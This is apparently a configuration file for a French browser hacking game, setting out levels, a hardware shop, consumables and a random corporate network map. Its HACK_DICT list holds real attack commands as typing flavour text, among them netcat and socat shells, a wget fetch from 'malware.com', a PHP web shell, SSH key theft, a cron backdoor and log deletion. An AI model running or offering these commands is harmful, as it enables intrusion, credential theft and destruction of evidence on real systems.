// src/data/gameConfig.js

export const XP_TABLE = Array.from({ length: 50 }, (_, i) => {
    if (i === 0) return 0;
    return Math.floor(1000 * Math.pow(i, 1.5));
});

export const HACK_DICT = {
  'Script Kiddie': [
    "nmap -sS -A target.com", 
    "hydra -l admin -P pass.txt ssh://target", 
    "sqlmap -u target.com/id=1 --dbs", 
    "nc -e /bin/sh 10.0.0.1 4444", 
    "whoami && id", 
    "ls -la /root", 
    "cat /etc/passwd", 
    "ping -c 4 127.0.0.1",
    "wget http://malware.com/payload.sh",
    "chmod +x exploit.sh",
    "rm -rf /var/log/apache2/*",
    "netstat -anp | grep 80",
    "traceroute 8.8.8.8",
    "curl -I www.target.com",
    "gobuster dir -u http://target.com -w common.txt"
  ],
  'Compétent': [
    "msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.0.0.1", 
    "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'", 
    "SELECT group_concat(username,0x3a,password) FROM users", 
    "find / -perm -u=s -type f 2>/dev/null", 
    "tcpdump -i eth0 -w capture.pcap",
    "echo '<?php system($_GET[\"cmd\"]); ?>' > shell.php",
    "cat /root/.ssh/id_rsa",
    "ssh-keygen -t rsa -b 4096",
    "burpsuite --project-file=audit.burp",
    "airmon-ng start wlan0 && airodump-ng wlan0mon",
    "hashcat -m 0 -a 0 hashes.txt rockyou.txt",
    "git clone https://github.com/exploit/cve-2024.git",
    "crontab -l > mycron; echo '* * * * * /tmp/backdoor' >> mycron",
    "history -c && history -w"
  ],
  'Dangereux': [
    "0x41414141_BUFFER_OVERFLOW_EXPLOIT_EIP", 
    "AES_256_CBC.decrypt(iv_data, secret_key)", 
    "LD_PRELOAD=/tmp/lib.so ./vulnerable_binary", 
    "iptables -I INPUT -s 10.0.0.5 -j ACCEPT", 
    "socat TCP4-LISTEN:4444,reuseaddr,fork EXEC:/bin/sh",
    "docker run -v /:/host -it ubuntu chroot /host",
    "objdump -d /bin/su | grep '<main>':",
    "arpspoof -i eth0 -t 192.168.1.1 192.168.1.5",
    "strings /dev/mem | grep 'password'",
    "powershell -NoP -NonI -W Hidden -Exec Bypass",
    "base64 -d <<< 'c2gtdmVyc2Uuc2g=' | bash",
    "gdb -q -x exploiter.py ./vulnerable_program",
    "chattr +i /tmp/persistence_mechanism",
    "proxytunnels -a 8080 -r 10.0.0.1:22 -d"
  ],
  'Elite': [
    "SYSTEM_CALL_EXECVE(0x08048000, ['/bin/sh'], NULL)", 
    "kernel_exploit_dirty_cow_v2 --inject-payload", 
    "k_mem_write(0xFFFFFFFFFFFFFFFF, 0x90909090)", 
    "SHADOW_BROKERS_ETERNALBLUE_MS17_010", 
    "xchg %rax, %rsp; ret; // STACK PIVOT",
    "ROP_CHAIN: POP RDI; RET; SYSTEM_ADDR",
    "HEAP_SPRAY(0x0c0c0c0c, SHELLCODE_LEN_4096)",
    "insmod rootkit.ko hide_pid=1337 hide_file=malware",
    "HEARTBLEED_LEAK_MEMORY_CHUNK_64KB_DUMP",
    "SHELLSHOCK_ENV_VAR='() { :;}; /bin/bash'",
    "SPECTRE_V1_SIDE_CHANNEL_CACHE_TIMING_ATTACK",
    "SIGRETURN_ORIENTED_PROGRAMMING_FRAME_FORGE",
    "TOCTOU_RACE_CONDITION_FILE_SWAP_SYMLINK"
  ],
  'Legendaire': [
    "GLOBAL_NSA_PRISM_BACKDOOR_BYPASS(LVL_5)", 
    "CORE_DUMP_0xFFFFFFFF_KERNEL_PANIC_INIT", 
    "QUANTUM_CRYPTO_BREAK_RSA_4096(BIT_FLIP)", 
    "ZERO_DAY_REMOTE_KERNEL_MEMORY_LEAK", 
    "ORBITAL_STRIKE_FIREWALL_DESTRUCTION",
    "SATELLITE_UPLINK_OVERRIDE_GPS_COORDS",
    "NEURAL_NET_POISONING_INJECTION_V7.9",
    "GRID_SHUTDOWN_PROTOCOL_INITIATED_BLACKOUT",
    "UEFI_BIOS_PERMANENT_BRICK_SEQUENCE_FLASH",
    "INTERNET_BACKBONE_BGP_HIJACK_GLOBAL_ROUTE",
    "AI_SINGULARITY_CONTAINMENT_BREACH_AUTH",
    "DARK_FIBER_PHYSICAL_LAYER_INTERCEPTION",
    "POLYMORPHIC_ENGINE_REWRITE_SIGNATURE_REALTIME"
  ]
};

export const HARDWARE_CATALOG = {
  cpu: [
    { level: 1, name: 'Potato Chip v1', cost: 0, reqLvl: 1, heat: 1, desc: 'Littéralement une patate avec des fils.' },
    { level: 2, name: 'Pentium Legacy', cost: 1200, reqLvl: 2, heat: 1.5, desc: 'Fait tourner le démineur (parfois).' },
    { level: 3, name: 'Core i3 Mobile', cost: 4500, reqLvl: 3, heat: 2, desc: 'Permet de hacker en écoutant du MP3.' },
    { level: 4, name: 'Ryzen 5 Hexacore', cost: 9000, reqLvl: 5, heat: 2.5, desc: 'Débloque les cibles Dangereuses.' },
    { level: 5, name: 'Threadripper Pro', cost: 18000, reqLvl: 8, heat: 3, desc: 'Chauffe autant que le soleil.' },
    { level: 6, name: 'Xeon Server Blade', cost: 45000, reqLvl: 12, heat: 4, desc: 'Débloque les cibles Élite.' },
    { level: 7, name: 'Quantum Core', cost: 150000, reqLvl: 20, heat: 5, desc: 'Hacke avant même que vous cliquiez.' },
  ],
  ram: [
    { level: 1, name: '256MB SDRAM', cost: 0, reqLvl: 1, bonus: 0, desc: "Je vous parle d'un temps, que les moins de 20 ans..." },
    { level: 2, name: '2GB DDR2 Stick', cost: 800, reqLvl: 2, bonus: 1, desc: 'Trouvée dans une poubelle.' },
    { level: 3, name: '8GB DDR4 Basic', cost: 3000, reqLvl: 3, bonus: 2, desc: '+2s Temps de Hack.' },
    { level: 4, name: '16GB RGB Gamer', cost: 7500, reqLvl: 5, bonus: 3, desc: 'Les lumières font aller plus vite (+3s).' },
    { level: 5, name: '32GB Low Latency', cost: 12000, reqLvl: 7, bonus: 5, desc: '+5s Temps de Hack.' },
    { level: 6, name: '128GB ECC Server', cost: 40000, reqLvl: 15, bonus: 8, desc: 'Plus de RAM que votre cerveau (+8s).' },
  ],
  cooling: [
    { level: 1, name: 'Human Breath', cost: 0, reqLvl: 1, cap: 1, desc: 'Soufflez fort sur le CPU.' },
    { level: 2, name: 'Desk Fan', cost: 500, reqLvl: 2, cap: 1.5, desc: 'Vole les papiers sur le bureau.' },
    { level: 3, name: 'Stock Cooler', cost: 1500, reqLvl: 3, cap: 2, desc: 'Bruit d\'avion au décollage.' },
    { level: 4, name: 'Copper Heatpipes', cost: 3500, reqLvl: 4, cap: 3, desc: 'Dissipation thermique décente.' },
    { level: 5, name: 'AIO Watercooling', cost: 8000, reqLvl: 8, cap: 4, desc: 'Risque de fuite minime.' },
    { level: 6, name: 'Liquid Nitrogen', cost: 25000, reqLvl: 15, cap: 6, desc: 'Glace instantanée.' },
  ],
  network: [
    { level: 1, name: 'Tin Can String', cost: 0, reqLvl: 1, speed: 7000, desc: 'Latence : Oui.' },
    { level: 2, name: 'Dial-Up Modem', cost: 1500, reqLvl: 2, speed: 6000, desc: '*Bruit de connexion infernal*' },
    { level: 3, name: 'DSL Broadband', cost: 6000, reqLvl: 5, speed: 4000, desc: 'Chargement des pages en 3s.' },
    { level: 4, name: 'Fiber Optic', cost: 15000, reqLvl: 10, speed: 2500, desc: 'Scan rapide, Jeu de ports lent.' },
    { level: 5, name: 'Satellite Uplink', cost: 40000, reqLvl: 18, speed: 1000, desc: 'Scan quasi-instantané.' },
  ],
  gpu: [
    { level: 0, name: 'No Display', cost: 0, reqLvl: 1, income: 0, desc: 'Écran noir (imagination requise).' },
    { level: 1, name: 'Integrated Chip', cost: 1000, reqLvl: 2, income: 1, desc: '$1/sec. Mine du Dogecoin.' },
    { level: 2, name: 'GTX 1060 Used', cost: 5000, reqLvl: 4, income: 3, desc: '$3/sec. Mine de l\'Ethereum.' },
    { level: 3, name: 'Mining Rig x2', cost: 12000, reqLvl: 8, income: 7, desc: '$7/sec. Chauffe la pièce.' },
    { level: 4, name: 'RTX 3080 Ti', cost: 20000, reqLvl: 10, income: 12, desc: '$12/sec. Ray Tracing ON.' },
    { level: 5, name: 'ASIC Farm', cost: 50000, reqLvl: 15, income: 25, desc: '$25/sec. Consomme une centrale nucléaire.' },
  ]
};

export const SOFTWARE_CATALOG = [
    { id: 'wiper_v1', name: 'CCleaner Crack', cost: 500, desc: '-10% Trace. "Peut contenir des virus".', type: 'consumable', effect: 'trace_down_10' },
    { id: 'wiper_v2', name: 'Log Wiper v2', cost: 2000, desc: '-30% Trace. Efface l\'historique.', type: 'consumable', effect: 'trace_down_30' },
    { id: 'wiper_mil', name: 'Military Scrubber', cost: 8000, desc: '-60% Trace. Comme si vous n\'étiez jamais venu.', type: 'consumable', effect: 'trace_down_60' },
    { id: 'cool_spray', name: 'Canned Air', cost: 300, desc: '-20°C Temp. Juste de l\'air comprimé.', type: 'consumable', effect: 'cool_down_20' },
    { id: 'liquid_cool', name: 'Emergency Coolant', cost: 1500, desc: '-50°C Temp. Ne pas boire.', type: 'consumable', effect: 'cool_down_50' },
    { id: 'root_kit', name: 'Script Kiddie Kit', cost: 5000, desc: '+500 XP Instantanés.', type: 'consumable', effect: 'xp_boost_500' }
];

export const DIFFICULTY_CONFIG = {
  'Script Kiddie': { color: 'text-emerald-400', time: 27, steps: 4, reqCpu: 1, xp: 200 },
  'Compétent': { color: 'text-blue-400', time: 53, steps: 5, reqCpu: 2, xp: 450 },
  'Dangereux': { color: 'text-yellow-400', time: 75, steps: 7, reqCpu: 4, xp: 1000 },
  'Elite': { color: 'text-orange-500', time: 95, steps: 10, reqCpu: 6, xp: 2000 },
  'Legendaire': { color: 'text-purple-400', time: 112, steps: 15, reqCpu: 7, xp: 6000 }
};

export const generateNetworkMap = (playerLvl = 1) => {
    const nodes = [];
    const corps = ["Arasaka", "Militech", "Weyland", "Tyrell", "Cyberdyne", "Umbrella", "Terrosa", "Harbivor", "Jobihèle", "Truckmaster", "Elette", "Somelink", "Fiberturbo", "Planecon", "Datastealer", "Cookiseller", "Marketodata", "Tesna"];
    const targetCorp = corps[Math.floor(Math.random() * corps.length)];

    // Couches du réseau
    const layers = [
        { id: 0, diff: 'Script Kiddie', count: 3, type: 'WEB', label: 'Public Webserver' },
        { id: 1, diff: 'Compétent', count: 2, type: 'DB', label: 'Corporate Database' },
        { id: 2, diff: 'Dangereux', count: 2, type: 'INFRA', label: 'Internal Network' },
        { id: 3, diff: 'Elite', count: 1, type: 'CORE', label: 'Mainframe Core' }
    ];

    // On ajoute un niveau de difficulté "Legendaire" si le joueur est haut niveau
    if (playerLvl >= 10) {
        layers.push({ id: 4, diff: 'Legendaire', count: 1, type: 'BOSS', label: 'Neural Uplink' });
    }

    layers.forEach(layer => {
        for (let i = 0; i < layer.count; i++) {
            const config = DIFFICULTY_CONFIG[layer.diff];
            nodes.push({
                id: `node_${layer.id}_${i}`,
                layer: layer.id,
                name: `${targetCorp}_${layer.type}_${i + 1}`,
                ip: `${10 + layer.id}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.X`,
                difficulty: layer.diff,
                reqCpu: config.reqCpu,
                budget: Math.floor(config.xp * 2.5 + (Math.random() * 500)),
                xp: config.xp,
                status: layer.id === 0 ? 'available' : 'locked', // Layer 0 est débloqué par défaut
                type: layer.type
            });
        }
    });

    return nodes;
};

export const GAME_VERSION = "v0.7.1";
export const GITHUB_URL = "https://github.com/guilyandeurv/io.rootdev";